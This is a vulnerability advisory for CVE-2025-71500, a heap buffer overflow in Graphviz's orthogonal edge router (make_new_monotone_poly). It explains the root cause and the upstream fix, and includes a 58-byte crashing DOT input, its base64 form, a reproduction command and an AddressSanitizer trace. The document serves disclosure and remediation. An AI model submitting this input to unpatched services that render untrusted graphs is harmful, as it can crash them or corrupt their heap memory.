# Graphviz: Heap Buffer Overflow in `make_new_monotone_poly()` (Ortho Router Vertex Chains)

- **Advisory ID:** MCSAID-2025-036
- **CVE ID:** [CVE-2025-71500](https://www.cve.org/CVERecord?id=CVE-2025-71500)
- **Reported:** 2025-10-29
- **Published:** 2026-12-22
- **Severity:** High (CVSS 7.8 – CVSS:3.1/AV:L/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:H)
- **CVSS 4.0:** 8.5 (CVSS:4.0/AV:L/AC:L/AT:N/PR:N/UI:P/VC:H/VI:H/VA:H/SC:N/SI:N/SA:N)
- **Vulnerability type:** Heap out-of-bounds write leading to denial of service and potential memory corruption
- **Current state:** Fix released by vendor in Graphviz 16.1.1
- **Exploitation:** Easy, not seen in the wild
- **Software:** [Graphviz](https://gitlab.com/graphviz/graphviz)
- **CWE:** [CWE-787: Out-of-bounds Write](https://cwe.mitre.org/data/definitions/787.html)
- **Discovered by:** Vlatko Kosturjak of Marlink Cyber

---

## Summary

Graphviz before 16.1.1 contains a heap buffer overflow in the orthogonal edge router (`splines=ortho`). To route edges, the router partitions the free space into monotone polygons. Each polygon vertex keeps track of the polygon chains passing through it in two fixed arrays of four elements, `vnext[4]` and `vpos[4]`. `make_new_monotone_poly()` (`lib/ortho/partition.c`) appends to these arrays without checking the element count. Graphs that induce more than four chains at one vertex overrun the arrays, corrupt the router's chain bookkeeping and lead to writes outside the heap-allocated chain table.

A 58-byte DOT file with `splines=ortho` and an extremely large node `height` triggers the overflow. It crashes `dot` and applications that use `libgvc` and can corrupt heap memory.

---

## Affected Versions

| Version | Status |
|---------|--------|
| Graphviz < 16.1.1 | Vulnerable |
| git master at commit `730974fb9ac4` (tested) | Vulnerable |
| Graphviz 16.1.1 and later | Fixed |

The CVE record lists all Graphviz versions before 16.1.1 as affected. A second, independent overflow with the same crash location, caused by invalid trapezoids, is tracked as CVE-2025-71501 ([MCSAID-2025-037](./MCSAID-2025-037-graphviz-heap-buffer-overflow-make-new-monotone-poly-invalid-trapezoids.md)).

---

## Impact

An attacker who can get a crafted DOT file processed with orthogonal edge routing can cause writes outside the bounds of heap objects in the router. The values written are vertex and chain indexes computed by the partitioning algorithm. The practical consequences are a crash (denial of service) or heap memory corruption, with potential impact on integrity and confidentiality. Code execution has not been demonstrated.

---

## Exploitation

Exploitation requires that a victim, or an automated service, lays out an attacker-supplied graph with the `dot` layout engine (the default engine of the `dot` command). No special command-line options, privileges or configuration are needed. The graph itself selects the orthogonal router with the `splines=ortho` attribute. The reproducer is 58 bytes long.

Typical exposure points are services and tools that render user-supplied DOT: documentation generators, wiki and issue-tracker plugins, CI pipelines, diagram-as-code tooling and any application that calls `gvLayout()`/`gvLayoutJobs()` from `libgvc` on untrusted input. We are not aware of exploitation in the wild.

---

## Details

### Root cause

The per-vertex chain information has room for exactly four chains:

`lib/ortho/partition.c` ([Graphviz 16.1.0, lines 65–70](https://gitlab.com/graphviz/graphviz/-/blob/16.1.0/lib/ortho/partition.c#L65-L70)):

```c
typedef struct {
  pointf pt;
  int vnext[4];         /* next vertices for the 4 chains */
  int vpos[4];          /* position of v in the 4 chains */
  int nextfree;
} vertexchain_t;
```

Every time a diagonal is added at a vertex, `make_new_monotone_poly()` records the new chain in the next free slot of both end points and increments their counters:

`lib/ortho/partition.c` ([Graphviz 16.1.0, lines 277–288](https://gitlab.com/graphviz/graphviz/-/blob/16.1.0/lib/ortho/partition.c#L277-L288)):

```c
  nf0 = vp0->nextfree;
  nf1 = vp1->nextfree;

  vp0->vnext[ip] = v1;

  vp0->vpos[nf0] = i;
  vp0->vnext[nf0] = chain[chain[i].next].vnum;
  vp1->vpos[nf1] = j;
  vp1->vnext[nf1] = v0;

  vp0->nextfree++;
  vp1->nextfree++;
```

`nextfree` is never compared with the array size. The original algorithm assumes that at most four chains meet in a vertex, but, as the upstream fix notes, the reproducer shows that this bound can be exceeded. Once `nextfree` reaches four, the stores to `vnext[nf]` and `vpos[nf]` leave their arrays: with this layout `vnext[4]` aliases `vpos[0]` and `vpos[4]` aliases the `nextfree` counter itself, and larger indexes reach the following elements of the heap-allocated vertex table.

These first out-of-bounds stores normally stay inside the vertex table allocation, so AddressSanitizer does not report them. The trace below shows where the corruption of the router's bookkeeping first becomes visible to it: a 4-byte write directly behind the end of a heap allocation made by `monotonate_trapezoids()`, in the same function.

### Proof of Concept

The issue was found by fuzzing the `dot` layout engine. The minimized crashing input (`crash_46.dot`, reported in [#2783](https://gitlab.com/graphviz/graphviz/-/issues/2783)):

```dot
graph{splines="ortho"0[0=""]2[height="30000000000000000"]}
```

The exact bytes of the input can be recreated from the base64 encoding attached to the report:

```bash
base64 -d > crash_46.dot <<'EOF'
Z3JhcGh7c3BsaW5lcz0ib3J0aG8iMFswPSIiXTJbaGVpZ2h0PSIzMDAwMDAwMDAwMDAwMDAwMCJd
fQ==
EOF
```

Command used to reproduce (ASan build of `dot`):

```bash
ASAN_OPTIONS='abort_on_error=1:symbolize=1:detect_leaks=0' LSAN_OPTIONS='detect_leaks=0' /htp/graphviz/graphviz-git/cmd/dot/.libs/dot_static -Kdot -Tdot /htp/graphviz/graphviz/afl/crashes/dedup/min/crash_46.dot
```

### ASan output

```
=================================================================
==2019460==ERROR: AddressSanitizer: heap-buffer-overflow on address 0x5160000023a0 at pc 0x57a700d5a9df bp 0x7fffa9dbc9f0 sp 0x7fffa9dbc9e0
WRITE of size 4 at 0x5160000023a0 thread T0
    #0 0x57a700d5a9de in make_new_monotone_poly /htp/graphviz/graphviz-git/lib/ortho/partition.c:282
    #1 0x57a700d5d307 in traverse_polygon /htp/graphviz/graphviz-git/lib/ortho/partition.c:533
    #2 0x57a700d5cd8d in traverse_polygon /htp/graphviz/graphviz-git/lib/ortho/partition.c:522
    #3 0x57a700d5dfa6 in traverse_polygon /htp/graphviz/graphviz-git/lib/ortho/partition.c:406
    #4 0x57a700d5c604 in traverse_polygon /htp/graphviz/graphviz-git/lib/ortho/partition.c:473
    #5 0x57a700d5c604 in traverse_polygon /htp/graphviz/graphviz-git/lib/ortho/partition.c:473
    #6 0x57a700d5c604 in traverse_polygon /htp/graphviz/graphviz-git/lib/ortho/partition.c:473
    #7 0x57a700d5dfa6 in traverse_polygon /htp/graphviz/graphviz-git/lib/ortho/partition.c:406
    #8 0x57a700d5ec4c in monotonate_trapezoids /htp/graphviz/graphviz-git/lib/ortho/partition.c:618
    #9 0x57a700d5f7c0 in partition /htp/graphviz/graphviz-git/lib/ortho/partition.c:699
    #10 0x57a700d56b5d in mkMaze /htp/graphviz/graphviz-git/lib/ortho/maze.c:488
    #11 0x57a700d2d35e in orthoEdges /htp/graphviz/graphviz-git/lib/ortho/ortho.c:1228
    #12 0x57a700b3c555 in dot_splines_ /htp/graphviz/graphviz-git/lib/dotgen/dotsplines.c:261
    #13 0x57a700b4fe73 in dot_splines /htp/graphviz/graphviz-git/lib/dotgen/dotsplines.c:485
    #14 0x57a700b2f884 in dotLayout /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:327
    #15 0x57a700b30896 in doDot /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:449
    #16 0x57a700b30896 in dot_layout /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:513
    #17 0x57a700c64408 in gvLayoutJobs /htp/graphviz/graphviz-git/lib/gvc/gvlayout.c:84
    #18 0x57a700b2d834 in main /htp/graphviz/graphviz-git/cmd/dot/dot.c:72
    #19 0x71484282a1c9 in __libc_start_call_main ../sysdeps/nptl/libc_start_call_main.h:58
    #20 0x71484282a28a in __libc_start_main_impl ../csu/libc-start.c:360
    #21 0x57a700b2d604 in _start (/htp/graphviz/graphviz-git/cmd/dot/.libs/dot_static+0xca604) (BuildId: 5c82ba8b3599aa975efddde03f8b07d16c52fede)

0x5160000023a0 is located 0 bytes after 544-byte region [0x516000002180,0x5160000023a0)
allocated by thread T0 here:
    #0 0x7148434fd340 in calloc ../../../../src/libsanitizer/asan/asan_malloc_linux.cpp:77
    #1 0x57a700d5e1f7 in gv_calloc ../../lib/util/alloc.h:36
    #2 0x57a700d5e1f7 in monotonate_trapezoids /htp/graphviz/graphviz-git/lib/ortho/partition.c:587
    #3 0x57a700d5f7c0 in partition /htp/graphviz/graphviz-git/lib/ortho/partition.c:699
    #4 0x57a700d56b5d in mkMaze /htp/graphviz/graphviz-git/lib/ortho/maze.c:488
    #5 0x57a700d2d35e in orthoEdges /htp/graphviz/graphviz-git/lib/ortho/ortho.c:1228
    #6 0x57a700b3c555 in dot_splines_ /htp/graphviz/graphviz-git/lib/dotgen/dotsplines.c:261
    #7 0x57a700b4fe73 in dot_splines /htp/graphviz/graphviz-git/lib/dotgen/dotsplines.c:485
    #8 0x57a700b2f884 in dotLayout /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:327
    #9 0x57a700b30896 in doDot /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:449
    #10 0x57a700b30896 in dot_layout /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:513
    #11 0x57a700c64408 in gvLayoutJobs /htp/graphviz/graphviz-git/lib/gvc/gvlayout.c:84
    #12 0x57a700b2d834 in main /htp/graphviz/graphviz-git/cmd/dot/dot.c:72
    #13 0x71484282a1c9 in __libc_start_call_main ../sysdeps/nptl/libc_start_call_main.h:58
    #14 0x71484282a28a in __libc_start_main_impl ../csu/libc-start.c:360
    #15 0x57a700b2d604 in _start (/htp/graphviz/graphviz-git/cmd/dot/.libs/dot_static+0xca604) (BuildId: 5c82ba8b3599aa975efddde03f8b07d16c52fede)

SUMMARY: AddressSanitizer: heap-buffer-overflow /htp/graphviz/graphviz-git/lib/ortho/partition.c:282 in make_new_monotone_poly
==2019460==ABORTING
```

The 544-byte region was allocated in `monotonate_trapezoids()`; its size is consistent with the table of monotone chain elements. The 4-byte write is located directly behind it.

Build and test platform: Ubuntu 24.04.3, Graphviz git master (commit `730974fb9ac4`), `dot_static` built with `-fsanitize=address`. Line numbers in the sanitizer output refer to that commit and can differ from the release source excerpts shown above.

---

## Mitigations

The fix replaces the fixed-size arrays by a dynamically growing list per vertex, removing the limit of four chains (excerpt of the relevant hunks):

```diff
--- a/lib/ortho/partition.c
+++ b/lib/ortho/partition.c
@@ -54,11 +54,14 @@ typedef struct {
   size_t prev;
 } monchain_t;
 
+typedef struct {
+  size_t next; ///< next vertex in the chain
+  size_t pos;  ///< position of vertex in the chain
+} vertex_t;
+
 typedef struct {
   pointf pt;
-  size_t vnext[4]; ///< next vertices for the 4 chains
-  size_t vpos[4];  ///< position of v in the 4 chains
-  int nextfree;
+  LIST(vertex_t) vertex;
 } vertexchain_t;
 
 static size_t chain_idx;
@@ -260,18 +271,11 @@ static size_t make_new_monotone_poly(vertexchain_t *vert, monchain_t *chain,
   chain[p].next = q;
   chain[q].prev = p;
 
-  nf0 = vp0->nextfree;
-  nf1 = vp1->nextfree;
-
-  vp0->vnext[ip] = v1;
+  LIST_AT(&vp0->vertex, ip)->next = v1;
 
-  vp0->vpos[nf0] = i;
-  vp0->vnext[nf0] = chain[chain[i].next].vnum;
-  vp1->vpos[nf1] = j;
-  vp1->vnext[nf1] = v0;
-
-  vp0->nextfree++;
-  vp1->nextfree++;
+  LIST_APPEND(&vp0->vertex,
+              (vertex_t){.next = chain[chain[i].next].vnum, .pos = i});
+  LIST_APPEND(&vp1->vertex, (vertex_t){.next = v0, .pos = j});
 
 #if DEBUG > 0
   fprintf(stderr, "make_poly: mcur = %" PRISIZE_T ", (v0, v1) = (%" PRISIZE_T ", %" PRISIZE_T ")\n",
```

The 16.1.1 changelog lists it as: "An ortho crash involving long vertex chains has been fixed. #2783".

- Upstream fix: [`9ac4b9e3d25c`](https://gitlab.com/graphviz/graphviz/-/commit/9ac4b9e3d25c7aef1bf0c31b802e825e8a666b85) – ortho: fix processing of graphs that induce >4 vertex chains
- Released in [Graphviz 16.1.1](https://gitlab.com/graphviz/graphviz/-/releases/16.1.1) (2026-11-08)

---

## Recommendations

- Upgrade to Graphviz 16.1.1 or later, or backport the upstream fix listed above.
- Services that render untrusted graphs and cannot upgrade immediately can reject or override `splines=ortho` as a temporary measure.
- Do not run unpatched versions of `dot` (or applications embedding `libgvc`) on DOT files from untrusted sources.
- Where untrusted graphs must be rendered (web services, documentation and CI pipelines, wiki or chat integrations), run the layout in a separate, sandboxed and resource-limited process so that a crash or memory corruption cannot affect the calling application.

---

## Timeline

- 2025-10-29 – Vulnerability reported to the Graphviz maintainers (GitLab issue #2783)
- 2026-10-22 – Fix committed upstream (`9ac4b9e3`)
- 2026-10-23 – Issue #2783 closed
- 2026-11-08 – Graphviz 16.1.1 released with the fix
- 2026-12-17 – CVE-2025-71500 published (CNA: VulnCheck)
- 2026-12-22 – Public advisory released

---

## References

- GitLab issue: [#2783 – AddressSanitizer: heap-buffer-overflow lib/ortho/partition.c:282 in make_new_monotone_poly](https://gitlab.com/graphviz/graphviz/-/issues/2783)
- Upstream fix: [ortho: fix processing of graphs that induce >4 vertex chains](https://gitlab.com/graphviz/graphviz/-/commit/9ac4b9e3d25c7aef1bf0c31b802e825e8a666b85)
- Release: [Graphviz 16.1.1](https://gitlab.com/graphviz/graphviz/-/releases/16.1.1)
- CVE record: [CVE-2025-71500](https://www.cve.org/CVERecord?id=CVE-2025-71500)
- VulnCheck advisory: [Graphviz before 16.1.1 Heap-based Buffer Overflow via make_new_monotone_poly](https://www.vulncheck.com/advisories/graphviz-before-16.1.1-heap-based-buffer-overflow-via-make-new-monotone-poly)
- Marlink Cyber Security Advisory: [MCSAID-2025-036](https://github.com/marlinkcyber/advisories/blob/main/advisories/MCSAID-2025-036-graphviz-heap-buffer-overflow-make-new-monotone-poly-vertex-chains.md)
- Software: [Graphviz](https://gitlab.com/graphviz/graphviz)
